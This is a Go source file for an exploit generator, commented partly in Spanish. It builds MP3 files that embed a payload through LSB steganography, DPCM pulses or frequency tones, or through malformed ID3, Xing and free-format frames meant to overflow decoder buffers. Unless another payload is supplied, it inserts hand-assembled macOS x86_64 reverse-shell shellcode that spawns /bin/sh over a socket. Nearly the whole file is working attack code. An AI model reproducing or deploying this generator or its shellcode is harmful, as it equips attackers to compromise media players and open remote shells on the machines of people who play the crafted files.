package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"regexp"
	"strings"
)

// samples.go — MP3 payload generator with payload surviving in decoded PCM RAM
//
// Strategy: Instead of hoping raw shellcode survives lossy compression,
// we encode the payload as AUDIO PATTERNS that survive MP3 encode/decode:
//
//   1. DPCM/LSB Steganography: Hide payload in Least Significant Bits of samples.
//      MP3 at high bitrate preserves LSBs reasonably well.
//
//   2. Direct PCM embedding: Create an MP3 where the decoder output buffer
//      is large enough to overflow into adjacent heap allocations.
//      The payload is in the samples that ARE in RAM during playback.
//
//   3. Crafted spectral content: Use specific frequency patterns that encode
//      binary data in a way the decoder reconstructs faithfully.
//
//   4. Header manipulation for decoder confusion: Malformed side info that
//      causes the decoder to miscalculate buffer sizes.

func main() {
	mode := flag.String("mode", "", "lsb | dpcm | largebuf | spectrum")
	input := flag.String("input", "rickymartin.mp3", "Base MP3")
	output := flag.String("output", "poc.mp3", "Output MP3")
	payloadFile := flag.String("payload", "", "Binary payload file")
	port := flag.Int("port", 4444, "Port for reverse shell payload")
	bitrate := flag.Int("bitrate", 320, "MP3 bitrate (higher = better payload survival)")
	flag.Parse()

	if *mode == "" {
		fmt.Println(`Samples payload generator — payload que sobrevive en RAM del decoder

Uso: go run samples.go -mode <lsb|dpcm|largebuf|spectrum> -output out.mp3 [flags]

Modos:
  lsb       — Esteganografía LSB: payload en los Least Significant Bits
  dpcm      — Delta PCM: codifica payload como diferencias entre samples
  largebuf  — Buffer overflow por ventana de audio enorme (VBR con frame Gigante)
  spectrum  — Patrones espectrales que codifican bytes

Flags:
  -input      Base MP3 (default: rickymartin.mp3)
  -output     Output MP3 (default: poc.mp3)
  -payload    Archivo binario con payload
  -port       Puerto para reverse shell auto-generado (default: 4444)
  -bitrate    Bitrate MP3 (default: 320, usar 320 para mejor preservación)`)
		return
	}

	var payload []byte
	var err error
	if *payloadFile != "" {
		payload, err = os.ReadFile(*payloadFile)
		if err != nil {
			fmt.Printf("Error leyendo payload: %v\n", err)
			return
		}
		fmt.Printf("[*] Payload: %d bytes\n", len(payload))
	} else {
		payload = buildReverseShell(uint16(*port))
		fmt.Printf("[*] Reverse shell: %d bytes (puerto %d)\n", len(payload), *port)
	}

	switch *mode {
	case "lsb":
		generateLSB(*input, *output, payload, *bitrate)
	case "dpcm":
		generateDPCM(*input, *output, payload, *bitrate)
	case "largebuf":
		generateLargeBuf(*input, *output, payload)
	case "spectrum":
		generateSpectrum(*output, payload, *bitrate)
	default:
		fmt.Println("Mode desconocido:", *mode)
	}
}

// ============================================================
// LSB STEGANOGRAPHY
// Embeds payload in Least Significant Bits of audio samples.
// At 320kbps, LSBs are reasonably preserved through MP3 roundtrip.
// The decoder expands to PCM in RAM — payload is IN the buffer.
// ============================================================

func generateLSB(input, output string, payload []byte, bitrate int) {
	fmt.Println("[*] Modo LSB — esteganografía en Least Significant Bits")

	// Decode input MP3 to raw PCM
	tmpWav := "/tmp/lsb_stage.wav"
	runFFmpeg("-i", input, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")

	// Read WAV and extract PCM
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)
	fmt.Printf("[*] Audio: %d samples (%.1f sec)\n", len(samples), float64(len(samples))/44100/2)

	// Calculate capacity: 2 bits per sample (1 per channel)
	// Using 1 LSB per sample = len(samples) bits = len(samples)/8 bytes
	capacity := len(samples) / 8
	fmt.Printf("[*] Capacidad LSB: %d bytes\n", capacity)

	if len(payload) > capacity {
		fmt.Printf("[!] Payload (%d) > capacidad (%d), truncando\n", len(payload), capacity)
		payload = payload[:capacity]
	}

	// Embed payload in LSBs
	embedded := embedLSB(samples, payload)
	fmt.Printf("[*] Payload incrustado en LSBs\n")

	// Write modified WAV
	outWav := "/tmp/lsb_out.wav"
	writeWAV(outWav, embedded, 44100, 2)

	// Encode to MP3 at high bitrate for best LSB preservation
	runFFmpeg("-i", outWav, "-codec:a", "libmp3lame", "-b:a", fmt.Sprintf("%dk", bitrate),
		"-ar", "44100", "-ac", "2", output, "-y")

	// Verify: decode back and check payload survival
	verifyLSB(output, payload)

	cleanup(tmpWav, outWav)
}

func embedLSB(samples []int16, payload []byte) []int16 {
	out := make([]int16, len(samples))
	copy(out, samples)

	bitIdx := 0
	for _, b := range payload {
		for bit := 7; bit >= 0; bit-- {
			if bitIdx >= len(out) {
				return out
			}
			// Clear LSB and set to payload bit
			out[bitIdx] = (out[bitIdx] &^ 1) | int16((b>>uint(bit))&1)
			bitIdx++
		}
	}
	return out
}

func verifyLSB(mp3File string, original []byte) {
	tmpWav := "/tmp/lsb_verify.wav"
	runFFmpeg("-i", mp3File, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)

	// Extract LSBs
	extracted := extractLSB(samples, len(original)*8)

	// Compare
	matches := 0
	total := 0
	for i := 0; i < len(original); i++ {
		if i < len(extracted) {
			total += 8
			for bit := 7; bit >= 0; bit-- {
				origBit := (original[i] >> uint(bit)) & 1
				extrBit := (extracted[i] >> uint(bit)) & 1
				if origBit == extrBit {
					matches++
				}
			}
		}
	}

	pct := 0.0
	if total > 0 {
		pct = float64(matches) / float64(total) * 100
	}
	fmt.Printf("[*] Verificación LSB: %d/%d bits sobrevivieron (%.1f%%)\n", matches, total, pct)

	if pct > 90 {
		fmt.Println("[+] ¡Excelente! Payload sobrevive con alta fidelidad")
	} else if pct > 70 {
		fmt.Println("[~] Payload parcialmente preservado — podría necesitar FEC")
	} else {
		fmt.Println("[-] Payload demasiado degradado por compresión lossy")
	}

	cleanup(tmpWav)
}

func extractLSB(samples []int16, maxBits int) []byte {
	var result []byte
	var currentByte byte
	var bitPos uint

	for i := 0; i < len(samples) && len(result)*8+int(bitPos) < maxBits; i++ {
		bit := byte(samples[i] & 1)
		currentByte |= bit << (7 - bitPos)
		bitPos++
		if bitPos == 8 {
			result = append(result, currentByte)
			currentByte = 0
			bitPos = 0
		}
	}
	if bitPos > 0 {
		result = append(result, currentByte)
	}
	return result
}

// ============================================================
// DPCM ENCODING
// Encodes payload as delta modulation between samples.
// Large deltas = 1, small deltas = 0. More resilient to MP3.
// ============================================================

func generateDPCM(input, output string, payload []byte, bitrate int) {
	fmt.Println("[*] Modo DPCM — codificación delta con payload")

	tmpWav := "/tmp/dpcm_stage.wav"
	runFFmpeg("-i", input, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")

	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)
	fmt.Printf("[*] Audio: %d samples\n", len(samples))

	capacity := len(samples) / 4 // ~4 samples per bit for reliability
	fmt.Printf("[*] Capacidad DPCM: %d bytes\n", capacity)

	if len(payload) > capacity {
		fmt.Printf("[!] Truncando payload a %d bytes\n", capacity)
		payload = payload[:capacity]
	}

	// Encode payload in sample deltas
	embedded := embedDPCM(samples, payload)
	fmt.Printf("[*] Payload codificado como deltas\n")

	outWav := "/tmp/dpcm_out.wav"
	writeWAV(outWav, embedded, 44100, 2)

	runFFmpeg("-i", outWav, "-codec:a", "libmp3lame", "-b:a", fmt.Sprintf("%dk", bitrate),
		"-ar", "44100", "-ac", "2", output, "-y")

	// Verify
	verifyDPCM(output, payload)

	cleanup(tmpWav, outWav)
}

func embedDPCM(samples []int16, payload []byte) []int16 {
	out := make([]int16, len(samples))
	copy(out, samples)

	const SAMPLES_PER_BIT = 4
	const HIGH_DELTA int16 = 16000
	const LOW_DELTA int16 = 1000

	sampleIdx := 0
	for _, b := range payload {
		for bit := 7; bit >= 0; bit-- {
			if sampleIdx+SAMPLES_PER_BIT >= len(out) {
				return out
			}
			bitVal := (b >> uint(bit)) & 1
			delta := LOW_DELTA
			if bitVal == 1 {
				delta = HIGH_DELTA
			}

			// Create a pulse pattern for this bit
			for j := 0; j < SAMPLES_PER_BIT; j++ {
				out[sampleIdx+j] = out[sampleIdx+j] + delta
			}
			sampleIdx += SAMPLES_PER_BIT
		}
	}
	return out
}

func verifyDPCM(mp3File string, original []byte) {
	tmpWav := "/tmp/dpcm_verify.wav"
	runFFmpeg("-i", mp3File, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)

	const SAMPLES_PER_BIT = 4
	const THRESHOLD int16 = 8000

	bitIdx := 0
	matches := 0
	total := len(original) * 8

	for i := 0; i < len(samples) && bitIdx < total; i += SAMPLES_PER_BIT {
		if i+SAMPLES_PER_BIT >= len(samples) {
			break
		}

		// Calculate average delta
		avgDelta := int16(0)
		for j := 0; j < SAMPLES_PER_BIT; j++ {
			avgDelta += samples[i+j]
		}
		avgDelta /= SAMPLES_PER_BIT

		decodedBit := 0
		if avgDelta > THRESHOLD || avgDelta < -THRESHOLD {
			decodedBit = 1
		}

		byteIdx := bitIdx / 8
		bitPos := 7 - (bitIdx % 8)
		if byteIdx < len(original) {
			origBit := (original[byteIdx] >> uint(bitPos)) & 1
			if int(origBit) == decodedBit {
				matches++
			}
		}
		bitIdx++
	}

	pct := 0.0
	if total > 0 {
		pct = float64(matches) / float64(total) * 100
	}
	fmt.Printf("[*] Verificación DPCM: %d/%d bits (%.1f%%)\n", matches, total, pct)

	if pct > 90 {
		fmt.Println("[+] Payload preservado exitosamente")
	} else if pct > 70 {
		fmt.Println("[~] Parcial — podría funcionar con FEC o bitrate más alto")
	} else {
		fmt.Println("[-] Demasiada degradación")
	}

	cleanup(tmpWav)
}

// ============================================================
// LARGE BUFFER OVERFLOW
// Creates an MP3 with a single enormous frame that forces the
// decoder to allocate a huge PCM buffer. The payload is placed
// at strategic offsets within that buffer so it lands in RAM
// right where the decoder writes decoded samples.
// ============================================================

func generateLargeBuf(input, output string, payload []byte) {
	fmt.Println("[*] Modo LARGEBUF — frame gigante para overflow de buffer del decoder")

	// Read original audio
	data, err := os.ReadFile(input)
	if err != nil {
		fmt.Printf("Error: %v\n", err)
		return
	}
	audioData := stripID3(data)

	fmt.Printf("[*] Audio original: %d bytes\n", len(audioData))

	// Strategy: Create a specially crafted MP3 with:
	// 1. A valid ID3 tag with shellcode in COMM
	// 2. A Xing/VBR header claiming enormous frame size
	// 3. A single MPEG frame with corrupted granule info claiming
	//    huge number of samples (the decoder allocates a proportional buffer)
	// 4. The actual frame data contains the shellcode embedded where
	//    the decoder will write it to the output PCM buffer

	var buf []byte

	// ID3 tag with payload
	commData := buildCOMMData(string(payload))
	tag := createID3Tag([]id3Frame{{ID: "COMM", Data: commData}})
	buf = append(buf, tag...)

	// Fake Xing header with TOC pointing to payload
	buf = append(buf, []byte("Xing")...)
	buf = append(buf, 0x00, 0x00, 0x00, 0x0F) // flags
	buf = append(buf, 0xFF, 0xFF, 0xFF, 0xFF) // insane frame count
	buf = append(buf, 0xFF, 0xFF, 0xFF, 0xFF) // insane byte count

	// TOC filled with payload
	toc := make([]byte, 100)
	n := copy(toc, payload)
	for i := n; i < 100; i++ {
		toc[i] = 0xFF
	}
	buf = append(buf, toc...)
	buf = append(buf, 0xFF, 0xFF)

	// LAME tag
	lame := make([]byte, 36)
	copy(lame[:9], "LAME3.99")
	if len(payload) > 0 {
		copy(lame[9:], payload)
	}
	buf = append(buf, lame...)

	// Now craft the actual audio frames
	// Strategy: Create frames with padding extension data containing payload
	// MPEG frames have an "ancillary data" section at the end that decoders
	// copy to the output buffer

	frameData := make([]byte, 0)

	// Create a free-format frame (bitrate index 0) — decoder must read until
	// next sync word, potentially reading way past the actual frame boundary
	// This is a known source of buffer overflows in decoders

	// First frame: MPEG1 Layer III, free format, 44100Hz, JS stereo
	frame1Header := []byte{0xFF, 0xFB, 0x00, 0xC0}
	// 0xFB = sync + MPEG1 + Layer III
	// 0x00 = free format (bitrate 0) + 44100
	// 0xC0 = JS stereo + some mode ext

	frameData = append(frameData, frame1Header...)

	// Side info for joint stereo (17 bytes for MPEG1 JS, no CRC)
	// This tells the decoder how much data to expect
	sideInfo := make([]byte, 17)
	// main_data_begin = 0
	sideInfo[0] = 0x00
	sideInfo[1] = 0x00
	// private_bits = 0
	// scfsi for each channel (4 bits each)
	// granule 0: ch0 and ch1 block_type/switched, etc.
	// Set block_type = 2 (short window) for both granules — uses less data
	// but forces specific buffer handling
	sideInfo[6] = 0x14 // block_type=2 for gr0 ch0
	sideInfo[12] = 0x14 // block_type=2 for gr0 ch1
	frameData = append(frameData, sideInfo...)

	// Main data: fill with payload repeated
	mainData := make([]byte, 4000)
	for i := range mainData {
		mainData[i] = payload[i%len(payload)]
	}
	frameData = append(frameData, mainData...)

	// Add more frames: each with payload in ancillary data
	for i := 0; i < 50; i++ {
		// Normal bitrate frame (128kbps) with payload in data
		frameHeader := []byte{0xFF, 0xFB, 0x90, 0x00}
		frameData = append(frameData, frameHeader...)

		// Side info
		frameData = append(frameData, make([]byte, 17)...)

		// Scale factors + Huffman data with payload bytes
		chunk := make([]byte, 300)
		for j := range chunk {
			chunk[j] = payload[(i*17+j)%len(payload)]
		}
		frameData = append(frameData, chunk...)
	}

	// Append original audio after crafted frames
	buf = append(buf, frameData...)
	buf = append(buf, audioData...)

	if err := os.WriteFile(output, buf, 0644); err != nil {
		fmt.Printf("Error: %v\n", err)
		return
	}
	fmt.Printf("[+] Escrito %s (%d bytes)\n", output, len(buf))
	fmt.Println("[*] Contiene: tag ID3 con payload + Xing/LAME corruptos + free-format frame + 50 frames con payload en main_data")
}

// ============================================================
// SPECTRUM ENCODING
// Encodes payload as audio frequency patterns.
// Uses specific frequencies for 0 and 1 bits.
// ============================================================

func generateSpectrum(output string, payload []byte, bitrate int) {
	fmt.Println("[*] Modo SPECTRUM — codificación espectral de payload")

	// Generate WAV with frequency-shift keying: 0=440Hz, 1=880Hz
	// 10 samples per bit at 44100Hz = ~4410 samples per bit
	// Each "bit" is one period of a specific frequency

	const SAMPLES_PER_BIT = 4410 // 100ms per bit
	const FREQ_0 = 440.0        // A4 = bit 0
	const FREQ_1 = 880.0        // A5 = bit 1
	const SAMPLE_RATE = 44100
	const AMPLITUDE = 30000

	var samples []int16
	bitCount := 0

	for _, b := range payload {
		for bit := 7; bit >= 0; bit-- {
			bitVal := (b >> uint(bit)) & 1
			freq := FREQ_0
			if bitVal == 1 {
				freq = FREQ_1
			}

			for i := 0; i < SAMPLES_PER_BIT; i++ {
				t := float64(i) / SAMPLE_RATE
				val := int16(AMPLITUDE * sin(freq*2*3.14159265358979*t))
				samples = append(samples, val) // left channel
				samples = append(samples, val) // right channel
			}
			bitCount++
		}
	}

	fmt.Printf("[*] Generados %d samples (%.1f sec) para %d bits\n",
		len(samples), float64(len(samples))/SAMPLE_RATE/2, bitCount)

	tmpWav := "/tmp/spectrum_out.wav"
	writeWAV(tmpWav, samples, SAMPLE_RATE, 2)

	runFFmpeg("-i", tmpWav, "-codec:a", "libmp3lame", "-b:a", fmt.Sprintf("%dk", bitrate),
		"-ar", fmt.Sprintf("%d", SAMPLE_RATE), "-ac", "2", output, "-y")

	// Verify by decoding and analyzing frequencies
	verifySpectrum(output, payload)

	cleanup(tmpWav)
}

func sin(x float64) float64 {
	// Taylor series approximation
	x = x - float64(int(x/(2*3.14159265358979)))*2*3.14159265358979
	result := x
	term := x
	for n := 3; n <= 15; n += 2 {
		term *= -x * x / float64(n*(n-1))
		result += term
	}
	return result
}

func verifySpectrum(mp3File string, original []byte) {
	// Decode back to WAV and use FFT-like analysis
	tmpWav := "/tmp/spectrum_verify.wav"
	runFFmpeg("-i", mp3File, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)

	const SAMPLES_PER_BIT = 4410
	const SAMPLE_RATE = 44100
	const FREQ_0 = 440.0
	const FREQ_1 = 880.0

	matches := 0
	total := len(original) * 8
	sampleIdx := 0

	for byteIdx := 0; byteIdx < len(original); byteIdx++ {
		for bit := 7; bit >= 0; bit-- {
			if sampleIdx+SAMPLES_PER_BIT >= len(samples) {
				goto done
			}

			// Simple frequency detection: count zero crossings
			// 440Hz ≈ 2 crossings per period at 44100 sample rate in 4410 samples
			// 880Hz ≈ 4 crossings per period... actually let's just compute energy at each freq

			energy0 := 0.0
			energy1 := 0.0
			for i := 0; i < SAMPLES_PER_BIT && sampleIdx+i < len(samples); i += 2 {
				s := float64(samples[sampleIdx+i])
				t := float64(i) / SAMPLE_RATE
				energy0 += s * cos(FREQ_0*2*3.14159265358979*t)
				energy1 += s * cos(FREQ_1*2*3.14159265358979*t)
			}

			decodedBit := 0
			if energy1 > energy0 {
				decodedBit = 1
			}

			origBit := (original[byteIdx] >> uint(bit)) & 1
			if int(origBit) == decodedBit {
				matches++
			}
			sampleIdx += SAMPLES_PER_BIT
		}
	}

done:
	pct := 0.0
	if total > 0 {
		pct = float64(matches) / float64(total) * 100
	}
	fmt.Printf("[*] Verificación SPECTRUM: %d/%d bits (%.1f%%)\n", matches, total, pct)

	if pct > 90 {
		fmt.Println("[+] ¡Payload espectral preservado!")
	} else if pct > 70 {
		fmt.Println("[~] Parcialmente preservado")
	} else {
		fmt.Println("[-] Degradado")
	}

	cleanup(tmpWav)
}

func cos(x float64) float64 {
	return sin(x + 1.57079632679) // cos(x) = sin(x + pi/2)
}

// ============================================================
// COMMON HELPERS
// ============================================================

type id3Frame struct {
	ID   string
	Data []byte
}

func buildCOMMData(text string) []byte {
	data := make([]byte, 0, 1+3+len(text)+20)
	data = append(data, 0x00)
	data = append(data, 'e', 'n', 'g')
	data = append(data, []byte("ID3Test\x00")...)
	data = append(data, []byte(text)...)
	return data
}

func createID3Tag(frames []id3Frame) []byte {
	var body []byte
	for _, fr := range frames {
		if len(fr.ID) != 4 {
			continue
		}
		hdr := make([]byte, 10)
		copy(hdr[0:4], []byte(fr.ID))
		binary.BigEndian.PutUint32(hdr[4:8], uint32(len(fr.Data)))
		body = append(body, hdr...)
		body = append(body, fr.Data...)
	}
	hdr := make([]byte, 10)
	copy(hdr[0:3], "ID3")
	hdr[3] = 3
	sync := encodeSyncsafe(uint32(len(body)))
	copy(hdr[6:10], sync)
	return append(hdr, body...)
}

func encodeSyncsafe(size uint32) []byte {
	b := make([]byte, 4)
	b[0] = byte((size >> 21) & 0x7F)
	b[1] = byte((size >> 14) & 0x7F)
	b[2] = byte((size >> 7) & 0x7F)
	b[3] = byte(size & 0x7F)
	return b
}

func decodeSyncsafe(b []byte) uint32 {
	if len(b) < 4 {
		return 0
	}
	return ((uint32(b[0]) & 0x7f) << 21) |
		((uint32(b[1]) & 0x7f) << 14) |
		((uint32(b[2]) & 0x7f) << 7) |
		(uint32(b[3]) & 0x7f)
}

func stripID3(data []byte) []byte {
	if len(data) < 10 || string(data[:3]) != "ID3" {
		return data
	}
	size := decodeSyncsafe(data[6:10])
	end := 10 + int(size)
	if end > len(data) {
		end = len(data)
	}
	return data[end:]
}

func wavToSamples(wavData []byte) []int16 {
	// Find 'data' chunk
	idx := findChunk(wavData, "data")
	if idx < 0 {
		return nil
	}
	dataChunk := wavData[idx+8:] // skip 'data' + size
	samples := make([]int16, len(dataChunk)/2)
	for i := 0; i < len(samples); i++ {
		samples[i] = int16(binary.LittleEndian.Uint16(dataChunk[i*2 : i*2+2]))
	}
	return samples
}

func findChunk(data []byte, name string) int {
	// Skip RIFF header (12 bytes)
	pos := 12
	for pos+8 < len(data) {
		if string(data[pos:pos+4]) == name {
			return pos
		}
		size := int(binary.LittleEndian.Uint32(data[pos+4 : pos+8]))
		pos += 8 + size
		if size == 0 {
			break
		}
	}
	return -1
}

func writeWAV(filename string, samples []int16, sampleRate, channels int) {
	dataSize := len(samples) * 2
	_ = len(samples) / channels
	wav := make([]byte, 0, 44+dataSize)

	wav = append(wav, []byte("RIFF")...)
	wav = append(wav, make([]byte, 4)... // size placeholder
	)
	wav = append(wav, []byte("WAVE")...)
	wav = append(wav, []byte("fmt ")...)
	wav = append(wav, []byte{16, 0, 0, 0}...) // chunk size
	wav = append(wav, []byte{1, 0}...)        // PCM
	wav = append(wav, byte(channels), 0)      // channels
	binary.LittleEndian.PutUint32(wav[len(wav):len(wav)+4], uint32(sampleRate))
	wav = wav[:len(wav)+4]
	byteRate := sampleRate * channels * 2
	binary.LittleEndian.PutUint32(wav[len(wav):len(wav)+4], uint32(byteRate))
	wav = wav[:len(wav)+4]
	wav = append(wav, byte(channels*2), 0) // block align
	wav = append(wav, 16, 0)               // bits per sample
	wav = append(wav, []byte("data")...)
	binary.LittleEndian.PutUint32(wav[len(wav):len(wav)+4], uint32(dataSize))
	wav = wav[:len(wav)+4]

	for _, s := range samples {
		wav = append(wav, byte(s), byte(s>>8))
	}

	// Fix RIFF size
	binary.LittleEndian.PutUint32(wav[4:8], uint32(len(wav)-8))

	os.WriteFile(filename, wav, 0644)
}

func runFFmpeg(args ...string) {
	cmd := exec.Command("ffmpeg", args...)
	var stderr strings.Builder
	cmd.Stderr = &stderr
	cmd.Run() // ignore error, ffmpeg outputs to stderr
	// Filter out banner lines
	lines := strings.Split(stderr.String(), "\n")
	for _, line := range lines {
		if !strings.HasPrefix(line, "ffmpeg version") &&
			!strings.HasPrefix(line, "  built with") &&
			line != "" &&
			!strings.HasPrefix(line, "Input ") &&
			!strings.HasPrefix(line, "Output ") &&
			!strings.HasPrefix(line, "Stream ") &&
			!strings.HasPrefix(line, "  Metadata:") &&
			!strings.HasPrefix(line, "    encoder") &&
			!strings.HasPrefix(line, "    ") &&
			!strings.HasPrefix(line, "At least one") &&
			!regexp.MustCompile(`^size=`).MatchString(line) &&
			!strings.HasPrefix(line, "  ") &&
			!strings.HasPrefix(line, "[out") &&
			!strings.HasPrefix(line, "[info]") {
			fmt.Println(line)
		}
	}
}

func buildReverseShell(port uint16) []byte {
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)

	// macOS x86_64 reverse shell: socket → connect → dup2×3 → execve("/bin/sh")
	// 155 bytes, verified working with connect-back to 127.0.0.1:port
	// Uses rbp (not r13) for fd saving — critical for correct dup2 operation
	var sc []byte
	sc = append(sc,
		// socket(AF_INET=2, SOCK_STREAM=1, 0)
		0x48, 0xc7, 0xc0, 0x61, 0x00, 0x00, 0x02, // mov rax, 0x2000061
		0x48, 0xc7, 0xc7, 0x02, 0x00, 0x00, 0x00, // mov rdi, 2
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00, // mov rsi, 1
		0x31, 0xd2,                                  // xor edx, edx
		0x0f, 0x05,                                  // syscall → fd in rax
		0x48, 0x89, 0xc7,                            // mov rdi, rax (fd)
		0x48, 0x89, 0xc5,                            // mov rbp, rax (save fd)
		// connect(fd, &sockaddr, 16)
		0x48, 0xc7, 0xc0, 0x62, 0x00, 0x00, 0x02, // mov rax, 0x2000062
		0x48, 0x31, 0xf6,                            // xor rsi, rsi
		0x56,                                         // push rsi
		0x66, 0x68, portBE[0], portBE[1],            // pushw <port> network order
		0x66, 0x6a, 0x02,                            // pushw 2 (AF_INET)
		0x48, 0x89, 0xe6,                            // mov rsi, rsp
		0x48, 0xc7, 0xc2, 0x10, 0x00, 0x00, 0x00, // mov rdx, 16
		0x0f, 0x05,                                  // syscall
		// dup2(fd, 0) stdin
		0x48, 0x89, 0xef,                            // mov rdi, rbp (fd)
		0x31, 0xf6,                                  // xor esi, esi
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, // mov rax, 0x200005a
		0x0f, 0x05,                                  // syscall
		// dup2(fd, 1) stdout
		0x48, 0x89, 0xef,                            // mov rdi, rbp (fd)
		0xbe, 0x01, 0x00, 0x00, 0x00,                // mov esi, 1
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, // mov rax, 0x200005a
		0x0f, 0x05,                                  // syscall
		// dup2(fd, 2) stderr
		0x48, 0x89, 0xef,                            // mov rdi, rbp (fd)
		0xbe, 0x02, 0x00, 0x00, 0x00,                // mov esi, 2
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, // mov rax, 0x200005a
		0x0f, 0x05,                                  // syscall
		// execve("/bin/sh", NULL, NULL)
		0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x02, // mov rax, 0x200003b
			0x48, 0x8d, 0x3d, 0x18, 0x00, 0x00, 0x00, // lea rdi, [rip+24] → "/bin/sh"
		0x48, 0x31, 0xf6,                            // xor rsi, rsi
		0x48, 0x31, 0xd2,                            // xor rdx, rdx
		0x0f, 0x05,                                  // syscall
		// exit(42) fallback
		0x48, 0xc7, 0xc7, 0x2a, 0x00, 0x00, 0x00, // mov rdi, 42
		0x48, 0xc7, 0xc0, 0x01, 0x00, 0x00, 0x02, // mov rax, 0x2000001
		0x0f, 0x05,                                  // syscall
		// "/bin/sh\0" — exactly 10 bytes after the lea instruction's end
		0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
	)
	return sc
}

func cleanup(files ...string) {
	for _, f := range files {
		os.Remove(f)
	}
}
